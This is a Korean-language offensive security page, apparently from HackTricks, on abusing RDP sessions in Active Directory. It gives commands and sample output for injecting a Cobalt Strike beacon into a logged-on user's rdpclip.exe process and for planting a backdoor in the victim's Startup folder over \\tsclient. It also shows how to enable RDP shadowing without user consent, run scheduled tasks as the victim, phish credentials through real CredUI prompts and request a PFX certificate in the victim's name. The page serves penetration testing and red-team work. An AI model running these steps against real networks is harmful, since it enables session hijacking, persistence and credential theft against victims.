# <span class="translation-source-anchor" id="rdp-sessions-abuse"></span>RDP 세션 악용

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="rdp-process-injection"></span>RDP 프로세스 인젝션

**외부 그룹**이 현재 도메인의 **컴퓨터**에 대한 **RDP 액세스 권한**을 가지고 있다면, 해당 컴퓨터를 장악한 공격자는 그룹 구성원이 연결할 때까지 기다릴 수 있습니다.

사용자가 RDP를 통해 연결하면 **공격자는 해당 사용자의 세션으로 피벗**하여 외부 도메인에서 그 사용자의 권한을 악용할 수 있습니다.

```bash
# Supposing the group "External Users" has RDP access in the current domain
## Find which computers they can access
## The easiest way would be with bloodhound, but you could also run:
Get-DomainGPOUserLocalGroupMapping -Identity "External Users" -LocalGroup "Remote Desktop Users" | select -expand ComputerName
#or
Find-DomainLocalGroupMember -GroupName "Remote Desktop Users" | select -expand ComputerName

# Then, compromise the listed machines, and wait til someone from the external domain logs in:
net logons
Logged on users at \\localhost:
EXT\super.admin

# With cobalt strike you could just inject a beacon inside of the RDP process
beacon> ps
 PID   PPID  Name                         Arch  Session     User
 ---   ----  ----                         ----  -------     -----
 ...
 4960  1012  rdpclip.exe                  x64   3           EXT\super.admin

beacon> inject 4960 x64 tcp-local
## From that beacon you can just run powerview modules interacting with the external domain as that user
```

**다른 도구를 사용해 세션을 탈취하는 다른 방법**은 [**이 페이지에서**](../../network-services-pentesting/pentesting-rdp.md#session-stealing) 확인하세요.

## <span class="translation-source-anchor" id="cross-session-authentication-relay"></span>세션 간 인증 릴레이

같은 호스트에서 낮은 권한의 셸을 가지고 있을 때, 다른 도메인 사용자의 **활성 콘솔 또는 RDP 세션**도 단서가 될 수 있습니다. DCOM을 이용한 세션 간 활성화는 해당 대화형 세션에서 적절한 COM 서버가 인증하도록 할 수 있으며, RemotePotato0 또는 KrbRelay 같은 도구를 사용해 그 인증을 캡처하거나 릴레이할 수 있습니다. 로그온한 사용자가 도메인 관리자일 필요는 없습니다. 예를 들어 gMSA 관리 암호를 읽을 권한처럼 범위가 제한된 디렉터리 권한만으로도 추가 피벗이 가능할 수 있습니다.<sup>[[6]](#references)[[7]](#references)[[9]](#references)</sup>

`query user`, `qwinsta` 또는 기존 winPEAS 세션 인벤토리에서 세션 ID와 사용자 ID를 확인하는 것부터 시작하세요. 이를 릴레이 경로의 증거가 아니라 **가능성 있는 후보**로 취급하세요. COM 클래스, 해당 클래스의 가장 및 인증 수준, 세션 접근성, 방화벽/OXID 라우팅, 대상 프로토콜 보호 기능, 로그온한 주체의 유효 권한이 모두 중요합니다. KrbRelay 문서에는 세션 간 LDAP, HTTP, SMB, NTLM 예제가 나와 있지만, 이러한 경로는 버전과 구성에 따라 달라집니다. LDAP 채널 바인딩은 대상 측의 또 다른 릴레이 방어 장벽입니다. 특히 RemotePotato0 프로젝트는 기존 RPC-to-LDAP 익스플로잇 시나리오가 2022년에 수정되었다고 설명합니다. 세션이 보인다는 이유만으로 LDAP 릴레이가 성공한다고 추정하지 마세요.<sup>[[6]](#references)[[7]](#references)[[8]](#references)[[10]](#references)</sup>

## RDPInception

사용자가 **RDP로 컴퓨터에 접속**할 때 그곳에서 **공격자**가 **기다리고** 있다면, 공격자는 **사용자의 RDP 세션에 비콘을 삽입할 수 있으며** , RDP로 접속할 때 **피해자가 드라이브를 마운트했다면** **공격자가 해당 드라이브에 접근할 수 있습니다**.

이 경우 **시작 폴더**에 **백도어**를 작성하여 **피해자의** **원래 컴퓨터**를 **장악**하면 됩니다.

```bash
# Wait til someone logs in:
net logons
Logged on users at \\localhost:
EXT\super.admin

# With cobalt strike you could just inject a beacon inside of the RDP process
beacon> ps
 PID   PPID  Name                         Arch  Session     User
 ---   ----  ----                         ----  -------     -----
 ...
 4960  1012  rdpclip.exe                  x64   3           EXT\super.admin

beacon> inject 4960 x64 tcp-local

# There's a UNC path called tsclient which has a mount point for every drive that is being shared over RDP.
## \\tsclient\c is the C: drive on the origin machine of the RDP session
beacon> ls \\tsclient\c

 Size     Type    Last Modified         Name
 ----     ----    -------------         ----
          dir     02/10/2021 04:11:30   $Recycle.Bin
          dir     02/10/2021 03:23:44   Boot
          dir     02/20/2021 10:15:23   Config.Msi
          dir     10/18/2016 01:59:39   Documents and Settings
          [...]

# Upload backdoor to startup folder
beacon> cd \\tsclient\c\Users\<username>\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup
beacon> upload C:\Payloads\pivot.exe
```

## <span class="translation-source-anchor" id="shadow-rdp"></span>RDP 섀도잉

피해자에게 **활성 RDP 세션**이 있는 호스트의 **로컬 관리자**라면, **암호를 탈취하거나 LSASS를 덤프하지 않고도 해당 데스크톱을 보거나 제어할** 수 있습니다.<sup>[[1]](#references)</sup>

이는 다음 위치에 저장된 **원격 데스크톱 서비스 섀도잉** 정책에 따라 달라집니다.<sup>[[2]](#references)</sup><sup>[[3]](#references)</sup>

```text
HKLM\Software\Policies\Microsoft\Windows NT\Terminal Services\Shadow
```

주요 값:

- `0`: Disabled
- `1`: `EnableInputNotify` (제어, 사용자 승인 필요)
- `2`: `EnableInputNoNotify` (제어, **사용자 승인 불필요**)
- `3`: `EnableNoInputNotify` (보기 전용, 사용자 승인 필요)
- `4`: `EnableNoInputNoNotify` (보기 전용, **사용자 승인 불필요**)

```cmd
:: Check the policy
reg query "HKLM\SOFTWARE\Policies\Microsoft\Windows NT\Terminal Services" /v Shadow

:: Enable interaction without consent
reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows NT\Terminal Services" /v Shadow /t REG_DWORD /d 2 /f

:: Enumerate sessions and shadow the target one
quser /server:<HOST>
mstsc /v:<HOST> /shadow:<SESSION_ID> /control /noconsentprompt /prompt
```

RDP로 연결한 권한이 높은 사용자가 잠금 해제된 데스크톱, KeePass 세션, MMC 콘솔, 브라우저 세션 또는 관리자 셸을 열어 둔 경우 특히 유용합니다.

## <span class="translation-source-anchor" id="scheduled-tasks-as-logged-on-user"></span>로그온한 사용자로 예약된 작업 실행

**로컬 관리자**이고 대상 사용자가 **현재 로그온한 상태**라면, 작업 스케줄러를 통해 **해당 사용자의 암호 없이 그 사용자로 코드**를 실행할 수 있습니다.<sup>[[1]](#references)</sup><sup>[[4]](#references)</sup>

이렇게 하면 피해자가 이미 사용 중인 로그온 세션을 실행 수단으로 활용할 수 있습니다.

```cmd
schtasks /create /S <HOST> /RU "<DOMAIN\\user>" /SC ONCE /ST 00:00 /TN "Updater" /TR "cmd.exe /c whoami > C:\\Windows\\Temp\\whoami.txt"
schtasks /run /S <HOST> /TN "Updater"
```

Notes:

- 사용자가 **로그온하지 않은 상태**라면, Windows에서 해당 사용자로 실행되는 작업을 만들 때 일반적으로 암호가 필요합니다.
- 사용자가 **로그온한 상태**라면, 작업에서 기존 로그온 컨텍스트를 재사용할 수 있습니다.
- 이는 LSASS에 접근하지 않고 피해자 세션에서 GUI 작업을 실행하거나 바이너리를 시작하는 실용적인 방법입니다.

## <span class="translation-source-anchor" id="credui-prompt-abuse-from-the-victim-session"></span>피해자 세션에서 CredUI 프롬프트 악용하기

**피해자의 대화형 데스크톱 내부에서** 코드를 실행할 수 있게 되면(예: **Shadow RDP** 또는 **해당 사용자로 실행되는 예약된 작업**을 통해), CredUI API를 사용해 **실제 Windows 자격 증명 프롬프트**를 표시하고 피해자가 입력한 자격 증명을 수집할 수 있습니다.<sup>[[1]](#references)</sup>

관련 API:

- `CredUIPromptForWindowsCredentials`
- `CredUnPackAuthenticationBuffer`

일반적인 흐름:

1. 피해자 세션에서 바이너리를 시작합니다.
2. 현재 도메인의 브랜딩과 일치하는 도메인 인증 프롬프트를 표시합니다.
3. 반환된 인증 버퍼를 언패킹합니다.
4. 제공된 자격 증명을 검증하고, 유효한 자격 증명이 입력될 때까지 선택적으로 프롬프트를 계속 표시합니다.

가짜 HTML 양식 대신 표준 Windows API가 프롬프트를 렌더링하므로 **호스트 내 피싱**에 유용합니다.

## <span class="translation-source-anchor" id="requesting-a-pfx-in-the-victim-context"></span>피해자 컨텍스트에서 PFX 요청하기

동일한 **사용자 권한으로 예약된 작업** 수단을 이용해 **로그온한 피해자 권한으로 인증서/PFX를 요청**할 수 있습니다. 이렇게 얻은 인증서는 나중에 해당 사용자로 **AD 인증**에 사용할 수 있으므로 암호를 훔칠 필요가 없습니다.<sup>[[1]](#references)</sup><sup>[[5]](#references)</sup>

상위 수준의 흐름:

1. 피해자가 로그온한 호스트에서 **로컬 관리자** 권한을 획득합니다.
2. **예약된 작업**을 사용해 피해자 권한으로 등록/내보내기 로직을 실행합니다.
3. 결과 PFX를 **내보냅니다**.
4. PFX를 PKINIT / 인증서 기반 AD 인증에 사용합니다.

후속 악용 사례는 AD CS 페이지를 참조하세요:

{{#ref}}
ad-certificates/account-persistence.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [SensePost - 계층화 모델을 통한 플랫 네트워크에서 잠긴 도메인으로](https://sensepost.com/blog/2026/from-flat-networks-to-locked-up-domains-with-tiering-models/)
- [2] [Microsoft Learn – `mstsc` 섀도 세션 옵션](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/mstsc)
- [3] [NetExec - Shadow RDP 플러그인 PR #465](https://github.com/Pennyw0rth/NetExec/pull/465)
- [4] [NetExec - schtask_as 모듈](https://github.com/Pennyw0rth/NetExec/blob/main/nxc/modules/schtask_as.py)
- [5] [NetExec - 예약된 작업을 통한 PFX 요청 PR #908](https://github.com/Pennyw0rth/NetExec/pull/908)
- [6] [RemotePotato0 - 세션 간 DCOM 활성화 및 현재 제한 사항](https://github.com/antonioCoco/RemotePotato0)
- [7] [KrbRelay - 세션 간 릴레이 예제 및 CLSID 요구 사항](https://github.com/cube0x0/KrbRelay)
- [8] [Microsoft - query session 명령](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/query-session)
- [9] [Microsoft - ms-DS-GroupMSAMembership 특성](https://learn.microsoft.com/en-us/windows/win32/adschema/a-msds-groupmsamembership)
- [10] [Microsoft - LDAP 채널 바인딩 및 릴레이 보호](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/ldap-channel-binding)

{{#include ../../banners/hacktricks-training.md}}
